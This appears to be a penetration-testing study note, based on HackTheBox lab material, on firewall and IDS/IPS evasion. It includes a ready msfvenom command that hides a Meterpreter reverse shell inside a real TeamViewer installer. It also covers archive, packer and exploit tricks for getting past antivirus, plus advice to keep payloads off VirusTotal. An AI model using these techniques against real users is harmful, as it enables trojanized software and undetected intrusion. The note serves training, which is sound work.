# Firewall and IDS/IPS Evasion (Simple Notes)

> **Simple idea:** Real company networks have antivirus, firewalls, and monitoring tools. This note covers how defenders catch attacks, and the basic ideas attackers use to stay hidden.

---

## 1. Basic Defender Terms (Interview Basics)

| Term | Easy Meaning | Simple Example |
| :--- | :--- | :--- |
| **Endpoint Protection** | Security software on **one** computer or server | Antivirus, host firewall (BitDefender, Malwarebytes, Avast) |
| **Perimeter Protection** | Security devices at the **main gate** of a network | Edge firewall, IDS/IPS between Internet and office network |
| **DMZ** | A **middle zone** for public servers (more trust than Internet, stricter rules than inside network) | Public websites or mail servers |
| **Security Policy** | A list of **Allow** and **Deny** rules (like CCNA ACLs) | Allow port `443`, block port `4444` |

---

## 2. 4 Ways Defenders Catch Attacks

| Method | How It Works (Simple) |
| :--- | :--- |
| **Signature-based** | Checks for an exact match with known bad files or attack patterns |
| **Heuristic / Anomaly** | Learns what "normal" looks like, then alerts on unusual behavior |
| **Stateful Protocol Analysis** | Checks if normal protocols (like HTTP or DNS) are being used in a strange way |
| **SOC (Live Monitoring)** | A security team watches live alerts and decides whether to block the threat |

---

## 3. Main Evasion Ideas

### A. Encrypted Traffic & Allowed Ports
* **MSF6 advantage:** Meterpreter usually runs in memory and sends traffic through an **AES-encrypted** tunnel. This makes it harder for network IDS/IPS tools to read what is inside.
* **Strict firewalls:** If normal reverse-shell ports (like `4444` or `1337`) are blocked, attackers try allowed protocols instead (for example, in the **2017 Equifax hack**, attackers used **DNS** to slowly steal data for months).

---

### B. Hide a Payload Inside a Real App (`-x` and `-k`)

Default `msfvenom` files are easily caught by antivirus. One trick is to hide your payload inside a real program (a **backdoored executable**).

#### Placeholders Reference

| Placeholder | What to Put Here | Simple Example |
| :--- | :--- | :--- |
| `<PAYLOAD>` | Exact payload name | `windows/meterpreter/reverse_tcp` |
| `<ATTACKER_IP>` | Your Kali / VPN IP (or `tun0` on HTB) | `10.10.14.2` |
| `<PORT>` | Listening port on your machine | `8080` |
| `<REAL_APP.exe>` | Normal Windows app file you want to hide inside | `~/Downloads/TeamViewer_Setup.exe` |
| `<ENCODER>` | Encoder name | `x86/shikata_ga_nai` |
| `<COUNT>` | How many times to encode | `5` |
| `<OUTPUT_FILE>` | Name of the final saved file | `~/Desktop/TeamViewer_Setup.exe` |

#### Command
```bash
msfvenom -p <PAYLOAD> LHOST=<ATTACKER_IP> LPORT=<PORT> -k -x <REAL_APP.exe> -e <ENCODER> -i <COUNT> -a x86 --platform windows -f exe -o <OUTPUT_FILE>
```
* **Use case:** Hide your reverse shell inside a real Windows installer so the normal app still opens and the payload runs in the background.
* **Example:**
  ```bash
  msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.2 LPORT=8080 -k -x ~/Downloads/TeamViewer_Setup.exe -e x86/shikata_ga_nai -i 5 -a x86 --platform windows -f exe -o ~/Desktop/TeamViewer_Setup.exe
  ```

#### Quick Flag Meaning
* **`-p`** — Picks the payload *(Note: the HTB example missed `-p`, which is why it read from STDIN and made a tiny 135-byte file!)*
* **`-x`** — Real app file used as a cover/template.
* **`-k`** — Keeps the real app working normally while the payload runs in a separate thread. *(If opened from the command line, a separate window can show up until the session closes.)*
* **`-e` / `-i`** — Picks an encoder and how many times to run it. *(Encoding alone usually cannot bypass modern AV/EDR, though it still helps clean payloads.)*
* **`-f exe` / `-o`** — Saves the output as a Windows `.exe` file.

---

### C. Password-Protected Archives (Transfer Trick Only)
* If you lock a file inside a **password-protected `.rar`/`.zip`** (HTB did this twice and removed the `.rar` name), many basic scanners cannot read inside.
* In HTB's VirusTotal test, detection dropped from **`11 / 59`** (`test.js`) to **`0 / 49`** (`test2` — notice fewer engines could scan it).
* **Important catch:** This mainly helps **move a file safely**. Admins may still get an *"unable to scan (password-locked)"* alert, and antivirus can scan the file again as soon as it is extracted on disk.

---

### D. Packers (Short Idea Only)
* A **packer** shrinks an app + payload into one file and adds small code to unpack it when the program runs.
* Common names: **UPX**, **Themida**, **MPRESS**. *(No need to memorize all names — modern AV/EDR often flags common packers like UPX anyway.)*

---

### E. Custom Exploit Coding (High Level)
* When writing custom exploits (like Buffer Overflows), avoid obvious repeating byte patterns and big plain NOP sleds, because IDS/IPS rules look for them.
* Change/randomize values like buffer offsets where possible, and test your exploit in a safe sandbox VM first.

---

## 4. Very Important OPSEC Rule: VirusTotal

> **Do not upload custom payloads or client files to VirusTotal** (including with `msf-virustotal`).

* VirusTotal warns that uploaded files are **shared with antivirus companies**.
* Once shared, your payload signature can quickly get added to AV databases and stop working.
* Test custom payloads in your own **offline/local VM** instead.
